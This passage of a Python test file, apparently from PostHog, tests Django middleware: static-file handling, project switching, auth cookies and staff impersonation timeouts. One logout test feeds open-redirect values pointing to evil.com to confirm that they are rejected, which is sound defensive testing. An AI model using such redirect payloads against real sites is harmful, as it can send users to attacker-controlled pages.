        response = ClientBuildSkewMiddleware(lambda request: HttpResponse(status=status_code))(request)

        expected_counts = dict(counts_before)
        if expected_labels:
            expected_counts[expected_labels] += 1
        assert self._skew_counts() == expected_counts
        assert response["X-PostHog-Build"] == "abc1234567"

    def test_leaves_non_api_responses_alone(self, _mock_commit: MagicMock) -> None:
        request = RequestFactory().get("/insights", HTTP_X_POSTHOG_CLIENT_BUILD="0123456789")
        counts_before = self._skew_counts()

        response = ClientBuildSkewMiddleware(lambda request: HttpResponse())(request)

        assert self._skew_counts() == counts_before
        assert "X-PostHog-Build" not in response


class TestFix204Middleware(SimpleTestCase):
    def test_no_content_response_has_no_body_or_content_length(self) -> None:
        def get_response(request: HttpRequest) -> HttpResponse:
            response = HttpResponse(b'{"ok": true}', status=204, content_type="application/json")
            response.headers["Content-Length"] = str(len(response.content))
            return response

        response = Fix204Middleware(get_response)(RequestFactory().post("/"))

        assert response.content == b""
        assert "Content-Length" not in response.headers


class TestMissingStaticFileMiddleware(SimpleTestCase):
    @parameterized.expand(
        [
            ("source_map", "/static/chunk-NOTBUILT.js.map"),
            ("nested_file", "/static/icons/missing.png"),
        ]
    )
    def test_a_static_file_that_does_not_exist_is_a_404_without_a_database_query(self, _name: str, path: str) -> None:
        # SimpleTestCase refuses database access. A signed-in browser sends a session cookie, so the
        # request carries one to prove that nothing loads the session or its user.
        self.client.cookies[settings.SESSION_COOKIE_NAME] = "a-session-key"

        response = self.client.get(path)

        assert response.status_code == 404
        assert response.headers["Content-Security-Policy"] == "default-src 'none'"
        assert response.headers["X-Frame-Options"] == "SAMEORIGIN"

    @parameterized.expand(
        [
            ("static_inside_another_path", "/api/static/chunk.js"),
            ("prefix_without_the_slash", "/staticfiles/chunk.js"),
            ("app_route", "/insights"),
        ]
    )
    def test_a_path_outside_static_reaches_the_rest_of_the_app(self, _name: str, path: str) -> None:
        reached = HttpResponse()

        response = MissingStaticFileMiddleware(lambda request: reached)(RequestFactory().get(path))

        assert response is reached


class TestUnversionedStaticPathMiddleware(SimpleTestCase):
    @parameterized.expand(
        [
            ("versioned_script", "/static/1.438.12/posthog-recorder.js", "/static/posthog-recorder.js"),
            ("prerelease_version", "/static/1.438.12-beta.1/array.js", "/static/array.js"),
            ("nested_file", "/static/1.438.12/icons/a.png", "/static/icons/a.png"),
            ("unversioned_script", "/static/posthog-recorder.js", "/static/posthog-recorder.js"),
            ("hashed_asset_folder", "/static/chunks/1.2.js", "/static/chunks/1.2.js"),
            ("version_outside_static", "/api/1.438.12/foo", "/api/1.438.12/foo"),
        ]
    )
    @override_settings(CLOUD_DEPLOYMENT=None, DEBUG=False)
    def test_rewrites_only_versioned_static_paths(self, _name: str, path: str, expected_path: str) -> None:
        seen_paths: list[str] = []

        def get_response(request: HttpRequest) -> HttpResponse:
            seen_paths.append(request.path_info)
            return HttpResponse()

        UnversionedStaticPathMiddleware(get_response)(RequestFactory().get(path))

        assert seen_paths == [expected_path]

    @parameterized.expand(
        [
            ("us_cloud", "US", False),
            ("eu_cloud", "EU", False),
            ("cloud_dev", "DEV", False),
            ("local_development", None, True),
        ]
    )
    def test_never_rewrites_outside_hobby(self, _name: str, cloud_deployment: str | None, debug: bool) -> None:
        seen_paths: list[str] = []

        def get_response(request: HttpRequest) -> HttpResponse:
            seen_paths.append(request.path_info)
            return HttpResponse()

        with override_settings(CLOUD_DEPLOYMENT=cloud_deployment, DEBUG=debug):
            UnversionedStaticPathMiddleware(get_response)(RequestFactory().get("/static/1.438.12/array.js"))

        assert seen_paths == ["/static/1.438.12/array.js"]

    def test_registered_only_in_hobby_and_before_whitenoise(self) -> None:
        middleware = list(settings.MIDDLEWARE)
        name = "posthog.middleware.UnversionedStaticPathMiddleware"
        registered_expected = derive_run_mode(base_variables.CLOUD_DEPLOYMENT, base_variables.DEBUG).is_hobby

        assert (name in middleware) == registered_expected
        if registered_expected:
            assert middleware.index(name) < middleware.index("whitenoise.middleware.WhiteNoiseMiddleware")


class TestAutoProjectMiddleware(APIBaseTest):
    # On Cloud there's an additional multi_tenancy_organizationbilling query
    second_team: Team
    third_team: Team
    no_access_team: Team
    base_app_query_budget: int

    @classmethod
    def setUpTestData(cls):
        super().setUpTestData()
        # 56, not 54: the app context serializes the project's tags, which costs one
        # indexed lookup on posthog_taggeditem per page load, and the organization it
        # serializes comes off the user's current_organization foreign key, which carries
        # no signed-BAA annotation, so the AI training lock costs one more indexed lookup.
        # +5: the app context also serializes the team's five extension configs, and each
        # request reads them on its own Team instance, one primary-key lookup each.
        cls.base_app_query_budget = 61
        # Create another team that the user does have access to
        cls.second_team = create_team(organization=cls.organization, name="Second Life")
        # A page load creates any missing config row, which adds an insert per config to its first
        # count. Create the rows here so that each count covers only the lookups.
        for team in (cls.team, cls.second_team):
            for config in (
                "revenue_analytics_config",
                "marketing_analytics_config",
                "customer_analytics_config",
                "workflows_config",
                "feature_flag_policy_config",
            ):
                getattr(team, config)

        # some teams have non-standard API tokens
        cls.third_team = create_team(organization=cls.organization, name="Third Life")
        cls.third_team.api_token = "sTMFPsFhdP1Ssg"
        cls.third_team.save()

        other_org = create_organization(name="test org")
        cls.no_access_team = create_team(organization=other_org)

    def setUp(self):
        super().setUp()
        # Reset back to initial team/org for each test
        self.user.current_team = self.team
        self.user.current_organization = self.organization
        # The page load reads a content type through Django's per-process cache. Without a reset, the query
        # counts depend on whether an earlier test in the same process already filled that cache.
        ContentType.objects.clear_cache()

    def app_context(self, response) -> dict:
        return response.context["posthog_app_context"]

    @override_settings(PERSON_ON_EVENTS_V2_OVERRIDE=False)
    def test_project_switched_when_accessing_dashboard_of_another_accessible_team(self):
        dashboard = Dashboard.objects.create(team=self.second_team)

        with self.assertNumQueries(
            FuzzyInt(0, self.base_app_query_budget + 10)
        ):  # AutoProjectMiddleware adds 4 queries + 1 from activity logging
            response_app = self.client.get(f"/dashboard/{dashboard.id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_dashboards_api = self.client.get(f"/api/projects/@current/dashboards/{dashboard.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_dashboards_api.status_code, 200)

    def test_project_switched_when_accessing_dashboard_of_another_accessible_team_with_trailing_slash(
        self,
    ):
        dashboard = Dashboard.objects.create(team=self.second_team)

        response_app = self.client.get(f"/dashboard/{dashboard.id}/")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_dashboards_api = self.client.get(f"/api/projects/@current/dashboards/{dashboard.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_dashboards_api.status_code, 200)

    def test_project_unchanged_when_accessing_dashboard_of_another_off_limits_team(
        self,
    ):
        _, _, third_team = Organization.objects.bootstrap(
            None,
            name="Third Party",
            slug="third-party",
            team_fields={"name": "Third Team"},
        )
        dashboard = Dashboard.objects.create(team=third_team)

        response_app = self.client.get(f"/dashboard/{dashboard.id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_dashboards_api = self.client.get(f"/api/projects/@current/dashboards/{dashboard.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.team.id)  # NOT third_team
        self.assertEqual(response_dashboards_api.status_code, 404)

    @override_settings(PERSON_ON_EVENTS_V2_OVERRIDE=False)
    def test_project_unchanged_when_accessing_dashboards_list(self):
        with self.assertNumQueries(FuzzyInt(0, self.base_app_query_budget + 4)):  # No AutoProjectMiddleware queries
            response_app = self.client.get(f"/dashboard")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.team.id)  # NOT third_team

    def test_project_switched_when_accessing_insight_of_another_accessible_team(self):
        # short_id is unique per team only, and this insight has the lower id, so an unscoped lookup finds it first
        Insight.objects.create(team=self.no_access_team, short_id="shared1")
        insight = Insight.objects.create(team=self.second_team, short_id="shared1")

        response_app = self.client.get(f"/insights/{insight.short_id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_insights_api = self.client.get(f"/api/projects/@current/insights/{insight.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_insights_api.status_code, 200)

    def test_staff_get_users_to_log_in_as_when_accessing_insight_of_off_limits_team(self):
        self.user.is_staff = True
        self.user.save()
        member = User.objects.create_and_join(self.no_access_team.organization, "member@example.com", None)
        insight = Insight.objects.create(team=self.no_access_team)

        response_app = self.client.get(f"/insights/{insight.short_id}")

        self.assertEqual(response_app.status_code, 200)
        suggested_users = self.app_context(response_app)["suggested_users_with_access"]
        self.assertEqual([user["email"] for user in suggested_users], [member.email])

    def test_project_switched_when_accessing_insight_edit_mode_of_another_accessible_team(
        self,
    ):
        insight = Insight.objects.create(team=self.second_team)

        response_app = self.client.get(f"/insights/{insight.short_id}/edit")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_insights_api = self.client.get(f"/api/projects/@current/insights/{insight.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_insights_api.status_code, 200)

    def test_project_switched_when_accessing_action_of_another_accessible_team(self):
        action = create_action(team=self.second_team)

        response_app = self.client.get(f"/action/{action.id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_actions_api = self.client.get(f"/api/projects/@current/actions/{action.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_actions_api.status_code, 200)

    def test_project_switched_when_accessing_cohort_of_another_accessible_team(self):
        cohort = Cohort.objects.create(team=self.second_team, created_by=self.user)

        response_app = self.client.get(f"/cohorts/{cohort.id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_cohorts_api = self.client.get(f"/api/projects/@current/cohorts/{cohort.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_cohorts_api.status_code, 200)

    @parameterized.expand(["feature_flags", "feature-flags"])
    @override_settings(PERSON_ON_EVENTS_V2_OVERRIDE=False)
    def test_project_switched_when_accessing_feature_flag_of_another_accessible_team(
        self,
        path: str,
    ) -> None:
        feature_flag = FeatureFlag.objects.create(team=self.second_team, created_by=self.user)

        with self.assertNumQueries(
            FuzzyInt(0, self.base_app_query_budget + 10)
        ):  # +1 from activity logging _get_before_update(), +1 from the credential review checks
            response_app = self.client.get(f"/{path}/{feature_flag.id}")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()
        response_feature_flags_api = self.client.get(f"/api/projects/@current/feature_flags/{feature_flag.id}/")

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.second_team.id)
        self.assertEqual(response_feature_flags_api.status_code, 200)

    @parameterized.expand(["feature_flags", "feature-flags"])
    @override_settings(PERSON_ON_EVENTS_V2_OVERRIDE=False)
    def test_project_unchanged_when_creating_feature_flag(self, path: str) -> None:
        with self.assertNumQueries(FuzzyInt(0, self.base_app_query_budget + 10)):
            response_app = self.client.get(f"/{path}/new")
        response_users_api = self.client.get(f"/api/users/@me/")
        response_users_api_data = response_users_api.json()
        self.user.refresh_from_db()

        self.assertEqual(response_app.status_code, 200)
        self.assertEqual(response_users_api.status_code, 200)
        self.assertEqual(response_users_api_data.get("team", {}).get("id"), self.team.id)

    def test_project_switched_when_accessing_another_project_by_id(self):
        project_1_request = self.client.get(f"/project/{self.team.pk}/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_1_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.team.id

        project_2_request = self.client.get(f"/project/{self.second_team.pk}/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_2_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.second_team.id

    def test_bootstrap_does_not_serialize_a_project_after_access_is_revoked(self):
        self.organization_membership.level = OrganizationMembership.Level.MEMBER
        self.organization_membership.save()
        response = self.client.get(f"/project/{self.second_team.pk}/home")
        assert response.status_code == 200
        self.user.refresh_from_db()
        assert self.user.current_team_id == self.second_team.pk

        self.organization.available_product_features = [
            {"key": AvailableFeature.ACCESS_CONTROL, "name": AvailableFeature.ACCESS_CONTROL},
            {"key": AvailableFeature.ROLE_BASED_ACCESS, "name": AvailableFeature.ROLE_BASED_ACCESS},
        ]
        self.organization.uses_most_specific_access_resolution = True
        self.organization.save()
        role = Role.objects.create(name="Project admins", organization=self.organization)
        RoleMembership.objects.create(role=role, user=self.user, organization_member=self.organization_membership)
        AccessControl.objects.create(
            team=self.second_team,
            resource="project",
            resource_id=str(self.second_team.pk),
            access_level="none",
            organization_member=self.organization_membership,
        )
        AccessControl.objects.create(
            team=self.second_team,
            resource="project",
            resource_id=str(self.second_team.pk),
            access_level="admin",
            role=role,
        )

        response = self.client.get(f"/project/{self.second_team.pk}/home")
        fetched = self.client.get(f"/project/{self.second_team.pk}/_app_context")

        assert response.status_code == 200
        assert self.app_context(response)["deferred"] is True
        assert fetched.status_code == 200
        merged_app_context = {**self.app_context(response), **fetched.json()["app_context"]}
        assert merged_app_context["current_team"] is None
        assert merged_app_context["current_project"] is None
        self.user.refresh_from_db()
        assert self.user.current_team_id is None

    def test_project_unchanged_when_accessing_inaccessible_project_by_id(self):
        project_1_request = self.client.get(f"/project/{self.team.pk}/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_1_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.team.id
        assert self.app_context(project_1_request)["project_access_denied"] is None

        project_2_request = self.client.get(f"/project/{self.no_access_team.pk}/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_2_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.team.id
        assert self.app_context(project_2_request)["project_access_denied"] == str(self.no_access_team.pk)

    def test_project_unchanged_when_accessing_missing_project_by_id(self):
        project_1_request = self.client.get(f"/project/{self.team.pk}/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_1_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.team.id

        project_2_request = self.client.get(f"/project/999999/home")
        response_users_api = self.client.get(f"/api/users/@me/")
        assert project_2_request.status_code == 200
        assert response_users_api.json().get("team", {}).get("id") == self.team.id
        assert self.app_context(project_2_request)["project_access_denied"] == "999999"

    def test_project_redirects_to_new_team_when_accessing_project_by_token(self):
        res = self.client.get(f"/project/{self.second_team.api_token}/home")
        assert res.status_code == 302
        assert res.headers["Location"] == f"/project/{self.second_team.pk}/home"

    def test_project_redirects_to_posthog_org_style_tokens(self):
        res = self.client.get(
            f"/project/{self.third_team.api_token}/replay/018f5c3e-1a17-7f2b-ac83-32d06be3269b?t=2601"
        )
        assert res.status_code == 302, res.content
        assert (
            res.headers["Location"]
            == f"/project/{self.third_team.pk}/replay/018f5c3e-1a17-7f2b-ac83-32d06be3269b?t=2601"
        )

    @parameterized.expand([("missing", None), ("inaccessible", "no_access_team")])
    def test_project_access_denied_when_accessing_unreachable_project_by_token(self, _name, team_attribute):
        token = getattr(self, team_attribute).api_token if team_attribute else "phc_123"

        res = self.client.get(f"/project/{token}/home")
        assert res.status_code == 200
        response_users_api = self.client.get(f"/api/users/@me/")
        assert response_users_api.json().get("team", {}).get("id") == self.team.id
        assert self.app_context(res)["project_access_denied"] == token

    def test_project_redirects_including_query_params(self):
        res = self.client.get(f"/project/{self.second_team.api_token}?t=1")
        assert res.status_code == 302
        assert res.headers["Location"] == f"/project/{self.second_team.pk}?t=1"

        res = self.client.get(f"/project/{self.second_team.api_token}/home?t=1")
        assert res.status_code == 302
        assert res.headers["Location"] == f"/project/{self.second_team.pk}/home?t=1"


@override_settings(CLOUD_DEPLOYMENT="US")  # As PostHog Cloud
class TestPostHogTokenCookieMiddleware(APIBaseTest):
    CONFIG_AUTO_LOGIN = False

    def test_logged_out_client(self):
        self.client.logout()
        response = self.client.get("/")
        self.assertEqual(0, len(response.cookies))

    def test_logged_in_client(self):
        self.client.force_login(self.user, backend="django.contrib.auth.backends.ModelBackend")
        response = self.client.get("/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        ph_project_token_cookie = response.cookies["ph_current_project_token"]
        self.assertEqual(ph_project_token_cookie.key, "ph_current_project_token")
        self.assertEqual(ph_project_token_cookie.value, self.team.api_token)
        self.assertEqual(ph_project_token_cookie["path"], "/")
        self.assertEqual(ph_project_token_cookie["samesite"], "Strict")
        self.assertEqual(ph_project_token_cookie["httponly"], "")
        self.assertEqual(ph_project_token_cookie["domain"], "posthog.com")
        self.assertEqual(ph_project_token_cookie["comment"], "")
        self.assertEqual(ph_project_token_cookie["secure"], True)
        self.assertEqual(ph_project_token_cookie["max-age"], 31536000)

        ph_project_name_cookie = response.cookies["ph_current_project_name"]
        self.assertEqual(ph_project_name_cookie.key, "ph_current_project_name")
        self.assertEqual(ph_project_name_cookie.value, self.team.name)
        self.assertEqual(ph_project_name_cookie["path"], "/")
        self.assertEqual(ph_project_name_cookie["samesite"], "Strict")
        self.assertEqual(ph_project_name_cookie["httponly"], "")
        self.assertEqual(ph_project_name_cookie["domain"], "posthog.com")
        self.assertEqual(ph_project_name_cookie["comment"], "")
        self.assertEqual(ph_project_name_cookie["secure"], True)
        self.assertEqual(ph_project_name_cookie["max-age"], 31536000)

        ph_instance_cookie = response.cookies["ph_current_instance"]
        self.assertEqual(ph_instance_cookie.key, "ph_current_instance")
        self.assertEqual(ph_instance_cookie.value, SITE_URL)
        self.assertEqual(ph_instance_cookie["path"], "/")
        self.assertEqual(ph_instance_cookie["samesite"], "Strict")
        self.assertEqual(ph_instance_cookie["httponly"], "")
        self.assertEqual(ph_instance_cookie["domain"], "posthog.com")
        self.assertEqual(ph_instance_cookie["comment"], "")
        self.assertEqual(ph_instance_cookie["secure"], True)
        self.assertEqual(ph_instance_cookie["max-age"], 31536000)

        ph_authenticated_cookie = response.cookies["ph_authenticated_us"]
        self.assertEqual(ph_authenticated_cookie.value, "1")
        self.assertEqual(ph_authenticated_cookie["path"], "/")
        self.assertEqual(ph_authenticated_cookie["samesite"], "Lax")
        self.assertEqual(ph_authenticated_cookie["httponly"], True)
        self.assertEqual(ph_authenticated_cookie["domain"], "posthog.com")
        self.assertEqual(ph_authenticated_cookie["secure"], True)
        self.assertNotIn("ph_authenticated_eu", response.cookies)
        self.assertLessEqual(ph_authenticated_cookie["max-age"], settings.SESSION_COOKIE_AGE)
        self.assertGreater(ph_authenticated_cookie["max-age"], settings.SESSION_COOKIE_AGE - 60)

        ph_last_login_method_cookie = response.cookies["ph_last_login_method"]
        self.assertEqual(ph_last_login_method_cookie.key, "ph_last_login_method")
        self.assertEqual(ph_last_login_method_cookie.value, "password")
        self.assertEqual(ph_last_login_method_cookie["path"], "/")
        self.assertEqual(ph_last_login_method_cookie["samesite"], "Strict")
        self.assertEqual(ph_last_login_method_cookie["httponly"], "")
        self.assertEqual(ph_last_login_method_cookie["domain"], "posthog.com")
        self.assertEqual(ph_last_login_method_cookie["comment"], "")
        self.assertEqual(ph_last_login_method_cookie["secure"], True)
        self.assertEqual(ph_last_login_method_cookie["max-age"], 31536000)

    def test_logout(self):
        self.client.force_login(self.user, backend="django.contrib.auth.backends.ModelBackend")
        response = self.client.get("/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        self.assertEqual(response.cookies["ph_current_project_token"].key, "ph_current_project_token")
        self.assertEqual(response.cookies["ph_current_project_token"].value, self.team.api_token)
        self.assertEqual(response.cookies["ph_current_project_token"]["max-age"], 31536000)

        self.assertEqual(response.cookies["ph_current_project_name"].key, "ph_current_project_name")
        self.assertEqual(response.cookies["ph_current_project_name"].value, self.team.name)
        self.assertEqual(response.cookies["ph_current_project_name"]["max-age"], 31536000)

        self.assertEqual(response.cookies["ph_current_instance"].key, "ph_current_instance")
        self.assertEqual(response.cookies["ph_current_instance"].value, SITE_URL)
        self.assertEqual(response.cookies["ph_current_instance"]["max-age"], 31536000)

        self.assertEqual(response.cookies["ph_last_login_method"].key, "ph_last_login_method")
        self.assertEqual(response.cookies["ph_last_login_method"].value, "password")
        self.assertEqual(response.cookies["ph_last_login_method"]["max-age"], 31536000)

        response = self.client.post("/logout/")

        # Check that the local cookies will be removed by having 'expires' in the past
        self.assertTrue(response.cookies["ph_current_project_token"]["expires"] == "Thu, 01 Jan 1970 00:00:00 GMT")
        self.assertTrue(response.cookies["ph_current_project_name"]["expires"] == "Thu, 01 Jan 1970 00:00:00 GMT")
        # We don't want to remove the ph_current_instance cookie
        self.assertNotIn("ph_current_instance", response.cookies)
        # ...but the region cookie has to go, or the OAuth picker redirects into a signed-out region
        self.assertEqual(response.cookies["ph_authenticated_us"]["expires"], "Thu, 01 Jan 1970 00:00:00 GMT")

        # Request a page after logging out
        response = self.client.get("/")

        # Check if the cookies are not present in the response
        self.assertNotIn("ph_current_project_token", response.cookies)
        self.assertNotIn("ph_current_project_name", response.cookies)


@override_settings(IMPERSONATION_TIMEOUT_SECONDS=100)
@override_settings(IMPERSONATION_IDLE_TIMEOUT_SECONDS=20)
@override_settings(ADMIN_PORTAL_ENABLED=True)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_KEY=None)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_SECRET=None)
class TestAutoLogoutImpersonateMiddleware(APIBaseTest):
    other_user: User

    def setUp(self):
        super().setUp()
        # Reset back to initial team/org for each test
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )

        self.user.is_staff = True
        self.user.save()

        # Use Django's standard Client instead of APIClient for these tests.
        # The loginas admin view expects form-encoded POST data, which is
        # Django Client's default (APIClient defaults to JSON).
        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def get_csrf_token_payload(self):
        return {}

    def login_as_other_user(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false", "reason": "Test impersonation"},
            follow=True,
        )

    def test_staff_user_can_login(self):
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email
        response = self.login_as_other_user()
        assert response.status_code == 200
        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

    def test_not_staff_user_cannot_login(self):
        self.user.is_staff = False
        self.user.save()
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email
        response = self.login_as_other_user()
        assert response.status_code == 200
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email

    def test_after_idle_timeout_api_requests_401(self):
        now = datetime(2024, 1, 1, 12, 0, 0)
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "other-user@posthog.com"
            assert res.json()["is_impersonated_until"] == "2024-01-01T12:00:20+00:00"
            assert self.client.session.get("session_created_at") == now.timestamp()

        # Move forward by 19
        now = now + timedelta(seconds=19)
        with time_machine.travel(now, tick=False):
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "other-user@posthog.com"
            assert res.json()["is_impersonated_until"] == "2024-01-01T12:00:39+00:00"

        # Past idle timeout
        now = now + timedelta(seconds=21)

        with time_machine.travel(now, tick=False):
            res = self.client.get("/api/users/@me")
            assert res.status_code == 401

    def test_after_total_timeout_api_requests_401(self):
        now = datetime(2024, 1, 1, 12, 0, 0)
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "other-user@posthog.com"
            assert res.json()["is_impersonated_until"] == "2024-01-01T12:00:20+00:00"
            assert self.client.session.get("session_created_at") == now.timestamp()

        for _ in range(4):
            # Move forward by 19 seconds 4 times for a total of 76 seconds
            now = now + timedelta(seconds=19)
            with time_machine.travel(now, tick=False):
                res = self.client.get("/api/users/@me")
                assert res.status_code == 200
                assert res.json()["email"] == "other-user@posthog.com"
                # Format exactly like the date above
                assert res.json()["is_impersonated_until"] == (now + timedelta(seconds=20)).strftime(
                    "%Y-%m-%dT%H:%M:%S+00:00"
                )

        now = now + timedelta(seconds=19)
        with time_machine.travel(now, tick=False):
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "other-user@posthog.com"
            # Even though below the idle timeout, we now see the total timeout as that is earlier
            assert res.json()["is_impersonated_until"] == "2024-01-01T12:01:40+00:00"

        # Now even less than the idle time will take us past the total timeout
        now = now + timedelta(seconds=10)

        with time_machine.travel(now, tick=False):
            res = self.client.get("/api/users/@me")
            assert res.status_code == 401

    def test_after_timeout_non_admin_page_redirects_to_admin(self):
        """When session times out on a non-admin page, redirect to /admin/."""
        now = datetime.now()
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()

        with time_machine.travel(now + timedelta(seconds=35), tick=False):
            res = self.client.get("/dashboards")
            assert res.status_code == 302
            assert res.headers["Location"] == "/admin/"

            # Verify we're back to original user
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "user1@posthog.com"

    def test_after_timeout_admin_page_redirects_to_intended_admin_page(self):
        """When session times out navigating to an admin page, redirect to that page."""
        third_user = User.objects.create_and_join(self.organization, email="third-user@posthog.com", password="123456")

        now = datetime.now()
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()

        with time_machine.travel(now + timedelta(seconds=35), tick=False):
            # Navigate to a different user's admin page
            res = self.client.get(f"/admin/posthog/user/{third_user.id}/change/")
            assert res.status_code == 302
            # Should redirect to the intended admin page, not the impersonated user's page
            assert res.headers["Location"] == f"/admin/posthog/user/{third_user.id}/change/"

            # Verify we're back to original user
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "user1@posthog.com"

    def test_explicit_logout_redirects_to_impersonated_user_admin(self):
        """When explicitly logging out via /logout, redirect to impersonated user's admin page."""
        now = datetime.now()
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()

            # Explicit logout via the main logout endpoint
            res = self.client.post("/logout/")
            assert res.status_code == 302
            assert res.headers["Location"] == f"/admin/posthog/user/{self.other_user.id}/change/"

            res = self.client.get(res.headers["Location"])
            assert [str(message) for message in res.context["messages"]] == [
                "You are now logged back in as user1@posthog.com."
            ]

            # Verify we're back to original user
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "user1@posthog.com"

    @parameterized.expand(
        [
            # A safe `next` lets staff return straight to the PostHog app.
            ("safe_next", "?next=/", "/"),
            # No `next` keeps the default admin change-page redirect.
            ("no_next", "", None),
            # Unsafe `next` values are ignored, falling back to the admin default.
            ("unsafe_scheme_relative", "?next=//evil.com/path", None),
            ("unsafe_absolute_url", "?next=https://evil.com", None),
        ]
    )
    def test_loginas_logout_redirect(self, _name, query_suffix, expected_location):
        """The loginas logout endpoint redirects to a safe `next` when given, otherwise to the admin change page."""
        now = datetime.now()
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()

            res = self.client.get(f"/admin/logout/{query_suffix}")
            assert res.status_code == 302
            assert res.headers["Location"] == (expected_location or f"/admin/posthog/user/{self.other_user.id}/change/")

            # Verify we're back to the original staff user
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "user1@posthog.com"

    def test_loginas_logout_with_next_returns_to_app_after_expiry(self):
        """Even when the session has expired server-side, `next` survives the middleware
        bounce so staff still land back in the PostHog app."""
        now = datetime.now()
        with time_machine.travel(now, tick=False):
            self.login_as_other_user()

        with time_machine.travel(now + timedelta(seconds=35), tick=False):
            # First hit: the auto-logout middleware restores the original login and
            # bounces back to the same path, preserving ?next=/.
            res = self.client.get("/admin/logout/?next=/")
            assert res.status_code == 302
            assert res.headers["Location"] == "/admin/logout/?next=/"

            # Second hit: no longer an impersonated session, so the view honors `next`.
            res = self.client.get("/admin/logout/?next=/")
            assert res.status_code == 302
            assert res.headers["Location"] == "/"

            # Verify we're back to the original staff user
            res = self.client.get("/api/users/@me")
            assert res.status_code == 200
            assert res.json()["email"] == "user1@posthog.com"


@override_settings(IMPERSONATION_TIMEOUT_SECONDS=100)
@override_settings(IMPERSONATION_IDLE_TIMEOUT_SECONDS=20)
@override_settings(ADMIN_PORTAL_ENABLED=True)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_KEY=None)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_SECRET=None)
class TestImpersonationReadOnlyMiddleware(APIBaseTest):
    other_user: User

    def setUp(self):
        super().setUp()
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )
        self.user.is_staff = True
